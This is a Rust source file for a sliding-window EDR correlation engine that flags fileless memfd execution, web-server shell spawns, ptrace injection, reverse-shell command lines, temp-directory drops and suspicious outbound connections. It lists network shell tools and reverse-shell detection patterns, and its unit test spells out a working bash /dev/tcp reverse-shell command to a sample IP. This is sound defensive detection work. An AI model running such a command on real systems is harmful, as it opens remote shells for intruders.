//! Bounded sliding-window EDR behavioral correlation engine.
//!
//! Correlates process lineage (`execve`, `memfd:`, `ptrace`, outbound sockets) together
//! with recent filesystem write events within a bounded time window to emit high-signal
//! [`EdrAlertRecord`] detections without unbounded memory growth.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::time::Duration;

use av_monitor::{ProcessEvent, ProcessEventKind, is_memfd_exe_path};
use av_quarantine::EdrAlertRecord;
use chrono::{DateTime, Utc};
use uuid::Uuid;

/// Default maximum number of tracked processes kept in the sliding-window lineage table.
pub const MAX_TRACKED_PROCESSES: usize = 4096;

/// Default maximum number of recently written staging file paths retained for cross-domain correlation.
pub const MAX_TRACKED_FILES: usize = 4096;

/// Server/network-facing daemon process names that should not spawn interactive shells.
const SERVER_PARENT_NAMES: &[&str] = &[
    "nginx",
    "apache2",
    "httpd",
    "caddy",
    "php-fpm",
    "node",
    "java",
    "tomcat",
    "gunicorn",
    "uvicorn",
    "mysqld",
    "postgres",
    "redis-server",
];

/// Interactive shells and lateral-movement interpreters suspicious when spawned by server daemons.
const SUSPICIOUS_CHILD_SHELLS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ash", "ksh", "nc", "ncat", "netcat", "socat", "python",
    "python3", "perl", "ruby",
];

/// World-writable staging directory prefixes commonly abused by droppers before execution.
const STAGING_DIR_PREFIXES: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/"];

/// Snapshot of a tracked process within the sliding correlation window.
#[derive(Debug, Clone)]
struct TrackedProcess {
    comm: String,
    parent_comm: Option<String>,
    exe_path: Option<PathBuf>,
    seen_at: DateTime<Utc>,
    spawned_from_server: bool,
    executed_from_temp: bool,
}

/// Sliding-window behavioral EDR correlation engine combining process telemetry and
/// recent filesystem activity into actionable [`EdrAlertRecord`] detections.
#[derive(Debug)]
pub struct CorrelationEngine {
    window: Duration,
    processes: HashMap<i32, TrackedProcess>,
    recent_file_writes: HashMap<PathBuf, DateTime<Utc>>,
}

impl CorrelationEngine {
    /// Creates a new [`CorrelationEngine`] with the specified sliding correlation `window`.
    ///
    /// Complexity: $O(1)$ time and space.
    pub fn new(window: Duration) -> Self {
        Self {
            window: window.max(Duration::from_secs(1)),
            processes: HashMap::new(),
            recent_file_writes: HashMap::new(),
        }
    }

    /// Records a filesystem creation or write event at `observed_at` so subsequent
    /// execution from staging paths within the sliding window triggers cross-domain correlation.
    ///
    /// Complexity: amortized $O(1)$ insertion, bounded by [`MAX_TRACKED_FILES`].
    pub fn record_file_write(&mut self, path: PathBuf, observed_at: DateTime<Utc>) {
        self.prune(observed_at);
        if self.recent_file_writes.len() >= MAX_TRACKED_FILES
            && let Some(oldest_key) = self
                .recent_file_writes
                .iter()
                .min_by_key(|(_, ts)| *ts)
                .map(|(k, _)| k.clone())
        {
            self.recent_file_writes.remove(&oldest_key);
        }
        self.recent_file_writes.insert(path, observed_at);
    }

    /// Evaluates a single [`ProcessEvent`] against all behavioral EDR correlation rules,
    /// updating internal sliding-window lineage state and returning any emitted alerts.
    ///
    /// Complexity: $O(1)$ amortized per event (bounded table sizes).
    pub fn evaluate_process_event(&mut self, event: &ProcessEvent) -> Vec<EdrAlertRecord> {
        self.prune(event.observed_at);
        let mut alerts = Vec::new();

        if event.kind == ProcessEventKind::Exit {
            self.processes.remove(&event.pid);
            return alerts;
        }

        let resolved_parent_comm = event.parent_comm.clone().or_else(|| {
            event
                .ppid
                .and_then(|ppid| self.processes.get(&ppid))
                .map(|p| p.comm.clone())
        });

        let parent_is_server = resolved_parent_comm
            .as_deref()
            .is_some_and(|name| is_name_in_list(name, SERVER_PARENT_NAMES));
        let child_is_shell = is_name_in_list(&event.comm, SUSPICIOUS_CHILD_SHELLS);
        let exec_from_temp = event.exe_path.as_deref().is_some_and(is_staging_temp_path);

        // Rule 1: Fileless execution via anonymous `memfd:` descriptor.
        let is_memfd = event.kind == ProcessEventKind::FilelessMemfdExec
            || event.exe_path.as_deref().is_some_and(is_memfd_exe_path);
        if is_memfd {
            alerts.push(build_alert(
                "EDR_FILELESS_MEMFD_EXEC",
                "Fileless execution detected from anonymous memfd descriptor",
                "critical",
                95,
                event,
                resolved_parent_comm.clone(),
                None,
            ));
        }

        // Rule 2: Server/network daemon spawning an interactive shell or interpreter.
        if matches!(
            event.kind,
            ProcessEventKind::Exec | ProcessEventKind::FilelessMemfdExec
        ) && parent_is_server
            && child_is_shell
        {
            alerts.push(build_alert(
                "EDR_WEBSERVER_SHELL_SPAWN",
                format!(
                    "Server process '{}' spawned shell/interpreter '{}'",
                    resolved_parent_comm.as_deref().unwrap_or("unknown"),
                    event.comm
                ),
                "critical",
                90,
                event,
                resolved_parent_comm.clone(),
                None,
            ));
        }

        // Rule 3: Process ptrace attachment (potential process injection / credential dumping).
        if event.kind == ProcessEventKind::PtraceAttach {
            alerts.push(build_alert(
                "EDR_PTRACE_PROCESS_INJECTION",
                format!(
                    "Process '{}' (pid={}) attached via ptrace by tracer pid={}",
                    event.comm,
                    event.pid,
                    event.tracer_pid.unwrap_or(0)
                ),
                "high",
                80,
                event,
                resolved_parent_comm.clone(),
                None,
            ));
        }

        // Rule 4: Reverse shell command-line pattern on Exec.
        if matches!(
            event.kind,
            ProcessEventKind::Exec | ProcessEventKind::FilelessMemfdExec
        ) && cmdline_looks_like_reverse_shell(&event.cmdline)
        {
            alerts.push(build_alert(
                "EDR_REVERSE_SHELL_CMDLINE",
                format!(
                    "Interactive reverse-shell command line observed in '{}'",
                    event.comm
                ),
                "critical",
                90,
                event,
                resolved_parent_comm.clone(),
                None,
            ));
        }

        // Rule 5: Cross-domain temporal correlation — file written to staging temp dir then executed.
        if matches!(
            event.kind,
            ProcessEventKind::Exec | ProcessEventKind::FilelessMemfdExec
        ) && let Some(ref exe) = event.exe_path
            && is_staging_temp_path(exe)
            && self.recent_file_writes.contains_key(exe)
        {
            alerts.push(build_alert(
                "EDR_TEMP_DIR_EXEC_AFTER_WRITE",
                format!(
                    "Recently dropped binary '{}' executed from temporary staging directory",
                    exe.display()
                ),
                "high",
                75,
                event,
                resolved_parent_comm.clone(),
                Some(exe.display().to_string()),
            ));
        }

        // Rule 6: Suspicious outbound network connection from server-spawned shell or temp binary.
        if event.kind == ProcessEventKind::OutboundConnection
            && let Some(ref remote_ip) = event.remote_addr
            && !is_loopback_addr(remote_ip)
        {
            let tracked = self.processes.get(&event.pid);
            let suspicious_origin = tracked.is_some_and(|t| {
                t.spawned_from_server
                    || t.executed_from_temp
                    || is_name_in_list(&t.comm, SUSPICIOUS_CHILD_SHELLS)
            }) || child_is_shell
                || parent_is_server
                || exec_from_temp;

            if suspicious_origin {
                alerts.push(build_alert(
                    "EDR_SUSPICIOUS_OUTBOUND_CONNECTION",
                    format!(
                        "Suspicious outbound connection from '{}' to {}:{}",
                        event.comm,
                        remote_ip,
                        event.remote_port.unwrap_or(0)
                    ),
                    "high",
                    75,
                    event,
                    resolved_parent_comm.clone(),
                    None,
                ));
            }
        }

        // Update bounded process lineage table.
        if self.processes.len() >= MAX_TRACKED_PROCESSES
            && !self.processes.contains_key(&event.pid)
            && let Some(oldest_pid) = self
                .processes
                .iter()
                .min_by_key(|(_, proc_rec)| proc_rec.seen_at)
                .map(|(pid, _)| *pid)
        {
            self.processes.remove(&oldest_pid);
        }

        self.processes
            .entry(event.pid)
            .and_modify(|existing| {
                existing.seen_at = event.observed_at;
                if existing.parent_comm.is_none() {
                    existing.parent_comm = resolved_parent_comm.clone();
                }
                if existing.exe_path.is_none() {
                    existing.exe_path = event.exe_path.clone();
                }
                existing.spawned_from_server |= parent_is_server;
                existing.executed_from_temp |= exec_from_temp;
            })
            .or_insert(TrackedProcess {
                comm: event.comm.clone(),
                parent_comm: resolved_parent_comm,
                exe_path: event.exe_path.clone(),
                seen_at: event.observed_at,
                spawned_from_server: parent_is_server,
                executed_from_temp: exec_from_temp,
            });

        alerts
    }

    /// Returns the number of processes currently tracked in the active sliding window.
    ///
    /// Complexity: $O(1)$ time and space.
    pub fn tracked_process_count(&self) -> usize {
        self.processes.len()
    }

    fn prune(&mut self, now: DateTime<Utc>) {
        let Ok(window_delta) = chrono::Duration::from_std(self.window) else {
            return;
        };
        let cutoff = now - window_delta;
        self.processes.retain(|_, rec| rec.seen_at >= cutoff);
        self.recent_file_writes.retain(|_, ts| *ts >= cutoff);
    }
}

fn build_alert(
    rule_id: &str,
    title: impl Into<String>,
    severity: &str,
    score: u32,
    event: &ProcessEvent,
    parent_comm: Option<String>,
    related_file: Option<String>,
) -> EdrAlertRecord {
    EdrAlertRecord {
        id: Uuid::new_v4().to_string(),
        rule_id: rule_id.to_string(),
        title: title.into(),
        severity: severity.to_string(),
        score,
        pid: event.pid,
        ppid: event.ppid,
        comm: event.comm.clone(),
        parent_comm,
        exe_path: event.exe_path.as_ref().map(|p| p.display().to_string()),
        cmdline: event.cmdline.clone(),
        remote_addr: event.remote_addr.clone(),
        remote_port: event.remote_port,
        related_file,
        observed_at: event.observed_at.to_rfc3339(),
    }
}

fn is_name_in_list(name: &str, list: &[&str]) -> bool {
    let base = name.rsplit('/').next().unwrap_or(name).to_ascii_lowercase();
    list.contains(&base.as_str())
}

fn is_staging_temp_path(path: &Path) -> bool {
    let s = path.to_string_lossy();
    STAGING_DIR_PREFIXES
        .iter()
        .any(|prefix| s.starts_with(prefix))
}

fn is_loopback_addr(addr: &str) -> bool {
    addr == "127.0.0.1" || addr == "::1" || addr == "0.0.0.0" || addr == "::"
}

fn cmdline_looks_like_reverse_shell(cmdline: &[String]) -> bool {
    if cmdline.is_empty() {
        return false;
    }
    let joined = cmdline.join(" ").to_ascii_lowercase();
    if joined.contains("/dev/tcp/") && (joined.contains("bash") || joined.contains("/bin/sh")) {
        return true;
    }
    if joined.contains("nc -e /bin/") || joined.contains("ncat -e /bin/") {
        return true;
    }
    if joined.contains("mkfifo ") && (joined.contains("/bin/sh") || joined.contains("bash")) {
        return true;
    }
    if (joined.contains("python") || joined.contains("python3"))
        && joined.contains("socket")
        && joined.contains("dup2")
    {
        return true;
    }
    false
}

#[cfg(test)]
mod tests {
    use av_monitor::ProcessBackendKind;

    use super::*;

    fn make_event(kind: ProcessEventKind, pid: i32, ppid: Option<i32>, comm: &str) -> ProcessEvent {
        ProcessEvent {
            kind,
            backend: ProcessBackendKind::LinuxProcfs,
            observed_at: Utc::now(),
            pid,
            ppid,
            uid: Some(1000),
            comm: comm.to_string(),
            exe_path: None,
            cmdline: Vec::new(),
            parent_comm: None,
            tracer_pid: None,
            remote_addr: None,
            remote_port: None,
        }
    }

    #[test]
    fn correlates_webserver_shell_memfd_ptrace_temp_exec_and_outbound() {
        let mut engine = CorrelationEngine::new(Duration::from_secs(300));

        // Benign nginx start -> zero alerts.
        let nginx = make_event(ProcessEventKind::Exec, 100, Some(1), "nginx");
        assert!(engine.evaluate_process_event(&nginx).is_empty());

        // nginx spawns interactive reverse shell bash -> 2 critical alerts.
        let mut shell = make_event(ProcessEventKind::Exec, 200, Some(100), "bash");
        shell.cmdline = vec![
            "bash".to_string(),
            "-i".to_string(),
            "-c".to_string(),
            "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1".to_string(),
        ];
        let alerts = engine.evaluate_process_event(&shell);
        assert!(
            alerts
                .iter()
                .any(|a| a.rule_id == "EDR_WEBSERVER_SHELL_SPAWN")
        );
        assert!(
            alerts
                .iter()
                .any(|a| a.rule_id == "EDR_REVERSE_SHELL_CMDLINE")
        );

        // Outbound C2 connection from that spawned shell -> high alert.
        let mut conn = make_event(ProcessEventKind::OutboundConnection, 200, Some(100), "bash");
        conn.remote_addr = Some("198.51.100.10".to_string());
        conn.remote_port = Some(4444);
        let net_alerts = engine.evaluate_process_event(&conn);
        assert!(
            net_alerts
                .iter()
                .any(|a| a.rule_id == "EDR_SUSPICIOUS_OUTBOUND_CONNECTION")
        );

        // Fileless memfd execution -> critical alert.
        let mut memfd = make_event(
            ProcessEventKind::FilelessMemfdExec,
            300,
            Some(200),
            "stage2",
        );
        memfd.exe_path = Some(PathBuf::from("/memfd:stage2 (deleted)"));
        assert!(
            engine
                .evaluate_process_event(&memfd)
                .iter()
                .any(|a| a.rule_id == "EDR_FILELESS_MEMFD_EXEC")
        );

        // Cross-domain temp write + execution -> high alert.
        let dropped = PathBuf::from("/tmp/dropper.elf");
        engine.record_file_write(dropped.clone(), Utc::now());
        let mut temp_exec = make_event(ProcessEventKind::Exec, 400, Some(1), "dropper.elf");
        temp_exec.exe_path = Some(dropped);
        assert!(
            engine
                .evaluate_process_event(&temp_exec)
                .iter()
                .any(|a| a.rule_id == "EDR_TEMP_DIR_EXEC_AFTER_WRITE")
        );

        // Ptrace attach -> high alert.
        let mut ptrace = make_event(ProcessEventKind::PtraceAttach, 100, Some(1), "nginx");
        ptrace.tracer_pid = Some(400);
        assert!(
            engine
                .evaluate_process_event(&ptrace)
                .iter()
                .any(|a| a.rule_id == "EDR_PTRACE_PROCESS_INJECTION")
        );
    }

    #[test]
    fn benign_user_commands_produce_zero_alerts() {
        let mut engine = CorrelationEngine::new(Duration::from_secs(300));
        let mut cargo = make_event(ProcessEventKind::Exec, 500, Some(1), "cargo");
        cargo.exe_path = Some(PathBuf::from("/home/user/.cargo/bin/cargo"));
        cargo.cmdline = vec!["cargo".to_string(), "test".to_string()];
        assert!(engine.evaluate_process_event(&cargo).is_empty());
    }
}
